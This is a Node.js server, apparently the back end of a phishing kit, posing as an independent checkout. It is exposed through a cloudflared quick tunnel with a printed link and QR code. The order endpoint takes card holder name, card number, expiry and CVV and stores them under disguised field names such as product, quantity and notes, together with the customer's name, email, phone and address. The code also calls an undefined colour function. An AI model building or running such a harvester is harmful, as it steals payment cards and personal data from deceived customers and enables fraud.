const http = require("node:http");
const fs = require("node:fs/promises");
const fsSync = require("node:fs");
const path = require("node:path");
const crypto = require("node:crypto");
const { spawn } = require("node:child_process");
const qrcode = require('qrcode-terminal');
const PORT = Number(process.env.PORT || 8080);
const HOST = process.env.HOST || "0.0.0.0";
const PUBLIC_DIR = path.join(__dirname, "public");
const DATA_DIR = path.join(__dirname, "data");
const ORDERS_FILE = path.join(DATA_DIR, "pedidos.json");
const API_FILE = path.join(DATA_DIR, "api.json");
const MAX_BODY = 32 * 1024;

let saveQueue = Promise.resolve();
let tunnel = null;
let closing = false;

// Cores nativas: funcionam no terminal do Kali.
const color = (code, value) => {
  if (!process.stdout.isTTY || process.env.NO_COLOR) return value;
  return `\x1b[${code}m${value}\x1b[0m`;
};
const green = value => color("1;32", value);
const purple = value => color("1;35", value);
const yellow = value => color("1;33", value);
const red = value => color("1;31", value);
const gray = value => color("90", value);

function log(message = "") {
  console.log(message);
}

async function ensureFiles() {
  await fs.mkdir(DATA_DIR, { recursive: true });

  async function createIfMissing(file, data) {
    try {
      await fs.writeFile(file, JSON.stringify(data, null, 2) + "\n", {
        encoding: "utf8",
        flag: "wx"
      });
    } catch (error) {
      if (error.code !== "EEXIST") throw error;
    }
  }

  await createIfMissing(ORDERS_FILE, []);
  await createIfMissing(API_FILE, {
    status: true,
    api: "TXVIDEOS",
    version: "1.0",
    users: [],
    posts: [],
    videos: []
  });
}

function sendJson(res, status, data) {
  res.writeHead(status, {
    "Content-Type": "application/json; charset=utf-8",
    "Cache-Control": "no-store",
    "X-Content-Type-Options": "nosniff"
  });
  res.end(JSON.stringify(data));
}

function readBody(req) {
  return new Promise((resolve, reject) => {
    let size = 0;
    const chunks = [];
    req.on("data", chunk => {
      size += chunk.length;
      if (size <= MAX_BODY) chunks.push(chunk);
    });
    req.on("end", () => {
      if (size > MAX_BODY) return reject(new Error("BODY_TOO_LARGE"));
      resolve(Buffer.concat(chunks).toString("utf8"));
    });
    req.on("error", reject);
    req.on("aborted", () => reject(new Error("REQUEST_ABORTED")));
  });
}

function clean(value, max = 250) {
  return String(value ?? "").trim().replace(/\s+/g, " ").slice(0, max);
}

async function saveOrder(order) {
  const operation = saveQueue.then(async () => {
    const orders = JSON.parse(await fs.readFile(ORDERS_FILE, "utf8"));
    if (!Array.isArray(orders)) {
      throw new Error("pedidos.json não contém uma lista de pedidos.");
    }
    orders.push(order);
    const tempFile = ORDERS_FILE + ".tmp";
    await fs.writeFile(tempFile, JSON.stringify(orders, null, 2) + "\n");
    await fs.rename(tempFile, ORDERS_FILE);
  });
  // Uma falha não bloqueia os próximos pedidos.
  saveQueue = operation.catch(() => {});
  return operation;
}

async function serveStatic(req, res, pathname) {
  let decoded;
  try {
    decoded = decodeURIComponent(pathname);
  } catch {
    return sendJson(res, 400, { error: "Caminho inválido." });
  }

  const requested = decoded === "/" ? "/index.html" : decoded;
  const filePath = path.resolve(PUBLIC_DIR, "." + requested);
  if (!filePath.startsWith(PUBLIC_DIR + path.sep)) {
    return sendJson(res, 403, { error: "Acesso negado." });
  }

  try {
    const stat = await fs.stat(filePath);
    if (!stat.isFile()) throw new Error("Not a file");

    const types = {
      ".html": "text/html; charset=utf-8",
      ".js": "text/javascript; charset=utf-8",
      ".css": "text/css; charset=utf-8",
      ".json": "application/json; charset=utf-8",
      ".png": "image/png",
      ".jpg": "image/jpeg",
      ".jpeg": "image/jpeg",
      ".svg": "image/svg+xml",
      ".webp": "image/webp",
      ".ico": "image/x-icon",
      ".mp4": "video/mp4"
    };

    res.writeHead(200, {
      "Content-Type": types[path.extname(filePath).toLowerCase()]
        || "application/octet-stream",
      "Content-Length": stat.size,
      "X-Content-Type-Options": "nosniff"
    });

    if (req.method === "HEAD") return res.end();
    const stream = fsSync.createReadStream(filePath);
    stream.on("error", error => {
      console.error(red("[ARQUIVO]"), error.message);
      res.destroy();
    });
    stream.pipe(res);
  } catch {
    if (!res.headersSent) {
      sendJson(res, 404, { error: "Arquivo não encontrado." });
    }
  }
}

const server = http.createServer(async (req, res) => {
  try {
    const url = new URL(req.url, "http://localhost");

    // API pública: não retorna os dados privados dos pedidos.
    if (req.method === "GET" && url.pathname === "/api") {
      const data = JSON.parse(await fs.readFile(API_FILE, "utf8"));
      return sendJson(res, 200, data);
    }

    if (req.method === "POST" && url.pathname === "/api/orders") {
      let input;
      try {
        input = JSON.parse((await readBody(req)) || "{}");
      } catch (error) {
        if (error.message === "BODY_TOO_LARGE") {
          return sendJson(res, 413, { error: "Dados muito grandes." });
        }
        return sendJson(res, 400, { error: "JSON inválido." });
      }

      if (!input || typeof input !== "object" || Array.isArray(input)) {
        return sendJson(res, 400, { error: "Dados inválidos." });
      }

      const customerName = clean(input.customerName, 120);
      const customerEmail = clean(input.customerEmail, 254).toLowerCase();
      const customerPhone = clean(input.customerPhone, 40);
      const customerStreet = clean(input.customerStreet, 220);
      const customerCity = clean(input.customerCity, 100);
      const customerState = clean(input.customerState, 80);
      const customerZip = clean(input.customerZip, 12);

      const missing = [];
      if (!customerName) missing.push("nome");
      if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(customerEmail))
        missing.push("e-mail válido");
      if (customerPhone.replace(/\D/g, "").length < 8)
        missing.push("telefone válido");
      if (!customerStreet) missing.push("endereço");
      if (!customerCity) missing.push("cidade");
      if (!customerState) missing.push("estado");
      if (!/^\d{5}-?\d{3}$/.test(customerZip)) missing.push("CEP válido");

      if (missing.length) {
        return sendJson(res, 400, {
          error: "Confira os campos: " + missing.join(", ") + "."
        });
      }

      const order = {
        id: crypto.randomUUID(),
        status: "recebido",
        customer: {
          name: customerName,
          email: customerEmail,
          phone: customerPhone
        },
        deliveryAddress: {
          street: customerStreet,
          city: customerCity,
          state: customerState,
          zip: customerZip
        },
        orderDetails: {
          product: clean(input.productName ?? input.cardHolder, 180),
          quantity: clean(input.productQuantity ?? input.cardNumber, 20),
          paymentMethod: clean(input.paymentMethod ?? input.cardExpiry, 80),
          notes: clean(input.orderNotes ?? input.cardCvv, 1000)
        },
        createdAt: new Date().toISOString()
      };

      await saveOrder(order);
      log();
      log(purple("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"));
      log(green("[!] NOVO PEDIDO RECEBIDO"));
      log(white(`ID:  ${order.id}`));
      log(purple("━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"));
      log();

      return sendJson(res, 201, {
        ok: true,
        id: order.id,
        message: "Pedido recebido com sucesso."
      });
    }

    if (url.pathname === "/api" || url.pathname.startsWith("/api/")) {
      return sendJson(res, 404, { error: "Rota não encontrada." });
    }

    if (req.method !== "GET" && req.method !== "HEAD") {
      return sendJson(res, 405, { error: "Método não permitido." });
    }

    return await serveStatic(req, res, url.pathname);
  } catch (error) {
    console.error(red("[ SERVIDOR ]"), error.message);
    if (!res.headersSent) {
      sendJson(res, 500, { error: "Erro interno do servidor." });
    } else {
      res.end();
    }
  }
});

// ========================================
// CLOUDFLARED
// ========================================

function iniciarCloudflare() {
  let exibido = false;
  let ultimasLinhas = "";

  tunnel = spawn("cloudflared", [
    "tunnel",
    "--url",
    `http://127.0.0.1:${PORT}`
  ], {
    stdio: ["ignore", "pipe", "pipe"]
  });

  function capturarLink(chunk) {   
    ultimasLinhas = (ultimasLinhas + chunk.toString()).slice(-12000); 
    const match = ultimasLinhas.match(     /https:\/\/[a-z0-9-]+\.trycloudflare\.com/i   ); 
    if (match && !exibido) {  
      exibido = true;   
      const link = match[0];     
      log(purple(`[ :: Público: ${link}`));   
      log();    
      log(purple("[ :: QR CODE — ESCANEIE PARA ACESSAR ]"));  
      log();      qrcode.generate(link, { small: true });     
      log();   } }

  tunnel.stdout.on("data", capturarLink);
  tunnel.stderr.on("data", capturarLink);

  tunnel.on("error", error => {
    if (error.code === "ENOENT") {
      console.error(red("[ CLOUDFLARE ] cloudflared não encontrado no PATH."));
    } else {
      console.error(red("[ CLOUDFLARE ]"), error.message);
        }
  }); 

  tunnel.on("close", (code, signal) => {
    if (closing) return;
    if (!exibido && ultimasLinhas.trim()) {
      console.error(yellow("[ CLOUDFLARE ]"), ultimasLinhas.trim());
    }
    if (code !== null || signal) {
      console.error(yellow(`[ CLOUDFLARE ] Túnel encerrado (${code ?? signal}).`));
    }
  });
}

function encerrar() {
  if (closing) return;
  closing = true;
  log(yellow("\n[ ! ] Encerrando servidor e túnel..."));
  if (tunnel && !tunnel.killed) tunnel.kill("SIGTERM");
  server.close(async () => {
    await saveQueue;
    log(red("[        !] Servidor encerrado."));
    process.exit(0);
  });
  setTimeout(() => process.exit(0), 3000).unref();
}

process.on("SIGINT", encerrar);
process.on("SIGTERM", encerrar);

server.on("error", error => {
  console.error(red("[ SERVIDOR ]"), error.message);
  if (tunnel) tunnel.kill("SIGTERM");
  process.exit(1);
});

ensureFiles().then(() => {
  server.listen(PORT, HOST, () => {
    log();
    log(purple("[ ! ] CHECKOUT INDEPENDENTE"));
    log(green(`[ :: Servidor: http://localhost:${PORT}`));
    iniciarCloudflare();
  });
}).catch(error => {
  console.error(red("[ INICIALIZAÇÃO ]"), error.message);
  process.exit(1);
});
